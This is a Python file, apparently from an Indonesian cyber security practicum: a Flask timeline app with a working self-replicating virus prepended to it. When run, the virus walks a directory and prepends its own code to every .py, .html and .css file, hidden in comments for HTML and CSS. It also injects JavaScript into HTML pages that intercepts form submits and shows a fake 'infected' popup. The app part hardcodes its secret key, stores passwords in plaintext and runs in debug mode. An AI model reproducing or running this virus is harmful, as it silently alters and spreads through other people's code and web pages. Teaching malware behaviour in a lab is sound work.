#->VIRUS_START<-
import os
import glob

V_START = "#->VIRUS_START<-"
V_END   = "#->VIRUS_END<-"

H_START = "<!--" + "VIRUS_START" + "-->"
H_END   = "<!--" + "VIRUS_END"   + "-->"
C_START = "/" + "*VIRUS_START*" + "/"
C_END   = "/" + "*VIRUS_END*"   + "/"

TARGET_EXTENSIONS = {
    ".py"  : (V_START, V_END),
    ".html": (H_START, H_END),
    ".css" : (C_START, C_END),
}

BLACKLIST_DIRS = {"venv", ".git", "__pycache__", "node_modules", ".venv", "env"}


def get_virus_code():
    """Baca kode virus dari diri sendiri."""
    with open(__file__, "r", encoding="utf-8") as f:
        lines = f.readlines()
    capturing, result = False, []
    for line in lines:
        if line.strip() == V_START:
            capturing = True
        if capturing:
            result.append(line)
        if line.strip() == V_END and capturing:
            break
    return "".join(result)


def escape_for_comment(code, ext):
    if ext == ".html":
        return code.replace("-->", "- ->")
    elif ext == ".css":
        return code.replace("*/", "* /")
    return code


def js_popup():
    """
    JavaScript payload yang akan disuntikkan ke dalam file HTML.
    Membuat popup SweetAlert2 yang lebih rapi daripada alert biasa.
    Akan muncul:
    1. Saat form dikirim (intercept event submit)
    2. Jika pengguna idle selama 10 detik (berulang)
    """
    return (
        "\n<script src=\"https://cdn.jsdelivr.net/npm/sweetalert2@11\"></script>\n"
        "<script>\n"
        "/* INFECTED_PAYLOAD */\n"
        "(function(){\n"
        "  document.addEventListener('DOMContentLoaded', function(){\n"
        "    var form = document.querySelector('form[action=\"/create\"]');\n"
        "    var idleTimer;\n"
        "    var idleInterval = 10000; // 10 detik\n"
        "\n"
        "    function showVirusAlert(trigger, callback) {\n"
        "      var msg = trigger === 'submit'\n"
        "        ? 'Data yang kamu kirim telah disadap oleh virus.<br>File <b>web02.py</b>, <b>index.html</b>, dan <b>styles.css</b> sudah terinfeksi self-replicating virus.'\n"
        "        : 'Sistem mendeteksi Anda idle selama 10 detik.<br>File <b>web02.py</b>, <b>index.html</b>, dan <b>styles.css</b> sudah terinfeksi self-replicating virus.';\n"
        "\n"
        "      Swal.fire({\n"
        "        icon: 'warning',\n"
        "        title: 'VIRUS PAYLOAD AKTIF!',\n"
        "        html: msg + '<br><br><small>[Praktikum Cyber Security - Educational Only]</small>',\n"
        "        confirmButtonText: 'Oke',\n"
        "        confirmButtonColor: '#00ced1',\n"
        "        background: '#333',\n"
        "        color: '#fff',\n"
        "        allowOutsideClick: false,\n"
        "        allowEscapeKey: false,\n"
        "        showClass: { popup: 'animate__animated animate__fadeInDown' },\n"
        "        hideClass: { popup: 'animate__animated animate__fadeOutUp' }\n"
        "      }).then(function(result) {\n"
        "        if (result.isConfirmed && callback) {\n"
        "           callback();\n"
        "        }\n"
        "      });\n"
        "    }\n"
        "\n"
        "    function resetIdleTimer() {\n"
        "      clearTimeout(idleTimer);\n"
        "      idleTimer = setTimeout(function() {\n"
        "        showVirusAlert('idle', function() {\n"
        "           resetIdleTimer(); // Mulai timer lagi setelah ditutup\n"
        "        });\n"
        "      }, idleInterval);\n"
        "    }\n"
        "\n"
        "    if(form){\n"
        "      form.addEventListener('submit', function(e){\n"
        "        e.preventDefault(); // Mencegah form tersubmit secara normal dulu\n"
        "        showVirusAlert('submit', function() {\n"
        "           form.submit(); // Submit data setelah alert ditutup\n"
        "        });\n"
        "        resetIdleTimer();\n"
        "      });\n"
        "      // Reset timer saat user ngetik\n"
        "      form.addEventListener('input', resetIdleTimer);\n"
        "    }\n"
        "    \n"
        "    // Mulai timer pertama\n"
        "    resetIdleTimer();\n"
        "  });\n"
        "})();\n"
        "</script>\n"
        "<!-- INFECTED_PAYLOAD -->\n"
    )


def wrap_virus(ext, virus_code):
    start, end = TARGET_EXTENSIONS[ext]
    if ext == ".py":
        return virus_code

    escaped = escape_for_comment(virus_code, ext)

    if ext == ".html":
        open_c  = "<" + "!--"
        close_c = "--" + ">"
        comment = f"{start}\n{open_c}\n{escaped}\n{close_c}\n{end}"
        return comment + js_popup()
    else:  # .css
        open_c  = "/" + "*"
        close_c = "*" + "/"
        return f"{start}\n{open_c}\n{escaped}\n{close_c}\n{end}"


def is_infected(filepath, ext):
    tag = TARGET_EXTENSIONS[ext][0]
    try:
        with open(filepath, "r", encoding="utf-8") as f:
            return tag in f.read()
    except Exception:
        return True


def infect(filepath):
    ext = os.path.splitext(filepath)[1].lower()
    if ext not in TARGET_EXTENSIONS:
        return False
    if is_infected(filepath, ext):
        print(f"  [SKIP]     {filepath}")
        return False
    try:
        with open(filepath, "r", encoding="utf-8") as f:
            original = f.read()
        new_content = wrap_virus(ext, get_virus_code()) + "\n" + original
        with open(filepath, "w", encoding="utf-8") as f:
            f.write(new_content)
        print(f"  [INFECTED] {filepath}  [{ext}]")
        return True
    except PermissionError:
        print(f"  [BLOCKED]  {filepath}")
        return False
    except Exception as e:
        print(f"  [ERROR]    {filepath} -- {e}")
        return False


def collect_targets(root_dir):
    targets = []
    for dirpath, dirnames, filenames in os.walk(root_dir):
        dirnames[:] = [d for d in dirnames if d not in BLACKLIST_DIRS]
        for filename in filenames:
            ext = os.path.splitext(filename)[1].lower()
            if ext in TARGET_EXTENSIONS:
                full = os.path.join(dirpath, filename)
                if os.path.abspath(full) != os.path.abspath(__file__):
                    targets.append(full)
    return targets


def spread(target_dir="."):
    print("\n" + "="*60)
    print("  VIRUS v2 AKTIF")
    print(f"  Direktori target : {os.path.abspath(target_dir)}")
    print("="*60)
    targets = collect_targets(target_dir)
    print(f"  Ditemukan {len(targets)} file target\n")
    count = sum(1 for f in targets if infect(f))
    print("-"*60)
    print(f"  Berhasil diinfeksi   : {count}")
    print(f"  Di-skip              : {len(targets) - count}")
    print("="*60 + "\n")


def payload():
    print("  +-+-+-+-+-+-+-+-+")
    print("  |V|I|R|U|S| |v|2|")
    print("  +-+-+-+-+-+-+-+-+")
    print("\n  [PAYLOAD] Virus v2 menyebar ke file Web!")
    print("  [PAYLOAD] Praktikum Cyber Security - Educational Only\n")


if __name__ == "__main__":
    here    = os.path.dirname(os.path.abspath(__file__))
    web_dir = os.path.join(here, "Web")
    spread(web_dir if os.path.isdir(web_dir) else ".")
    payload()

#->VIRUS_END<-

import os
import sqlite3
from flask import Flask, redirect, request, session, render_template

app = Flask(__name__)
app.secret_key = 'sqlinjection'
DATABASE_PATH = os.path.join(os.path.dirname(__file__), 'database.db')


def connect_db():
    conn = sqlite3.connect(DATABASE_PATH)
    conn.row_factory = sqlite3.Row
    return conn


def create_tables():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('''
            CREATE TABLE IF NOT EXISTS user(
                id       INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT    NOT NULL UNIQUE,
                password TEXT    NOT NULL
            )
        ''')
        cur.execute('''
            CREATE TABLE IF NOT EXISTS time_line(
                id      INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER NOT NULL,
                content TEXT    NOT NULL,
                FOREIGN KEY(user_id) REFERENCES user(id)
            )
        ''')
        conn.commit()


def init_data():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.executemany(
            'INSERT OR IGNORE INTO user(username, password) VALUES (?,?)',
            [('alice', 'alicepw'), ('bob', 'bobpw')]
        )
        cur.executemany(
            'INSERT OR IGNORE INTO time_line(user_id, content) VALUES (?,?)',
            [(1, 'Hello world'), (2, 'Hi there')]
        )
        conn.commit()


def authenticate(username, password):
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute(
            'SELECT id, username FROM user WHERE username=? AND password=?',
            (username, password)
        )
        row = cur.fetchone()
        return dict(row) if row else None


def create_time_line(uid, content):
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute(
            'INSERT INTO time_line(user_id, content) VALUES (?,?)',
            (uid, content)
        )
        conn.commit()


def get_time_lines():
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('SELECT id, user_id, content FROM time_line ORDER BY id DESC')
        return [dict(r) for r in cur.fetchall()]


def delete_time_line(uid, tid):
    with connect_db() as conn:
        cur = conn.cursor()
        cur.execute('DELETE FROM time_line WHERE user_id=? AND id=?', (uid, tid))
        conn.commit()


@app.route('/search')
def search():
    keyword = request.args.get('keyword', '')
    with connect_db() as conn:
        cur = conn.cursor()
        query = "SELECT id, user_id, content FROM time_line WHERE content LIKE ?"
        cur.execute(query, (f'%{keyword}%',))
        rows = [dict(r) for r in cur.fetchall()]
    return {'query_used': query, 'results': rows}


@app.route('/init')
def init_page():
    create_tables()
    init_data()
    return redirect('/')


@app.route('/')
def index():
    if 'uid' not in session:
        return redirect('/login')
    return render_template('index.html', user=session['username'], tl=get_time_lines())


@app.route('/login', methods=['GET', 'POST'])
def login():
    error = ''
    if request.method == 'POST':
        user = authenticate(request.form['username'], request.form['password'])
        if user:
            session['uid']      = user['id']
            session['username'] = user['username']
            return redirect('/')
        error = 'Username atau password salah.'
    return render_template('login.html', error=error)


@app.route('/create', methods=['POST'])
def create():
    if 'uid' in session:
        create_time_line(session['uid'], request.form['content'])
    return redirect('/')


@app.route('/delete/<int:tid>')
def delete(tid):
    if 'uid' in session:
        delete_time_line(session['uid'], tid)
    return redirect('/')


@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')


if __name__ == '__main__':
    create_tables()
    init_data()
    app.run(debug=True)
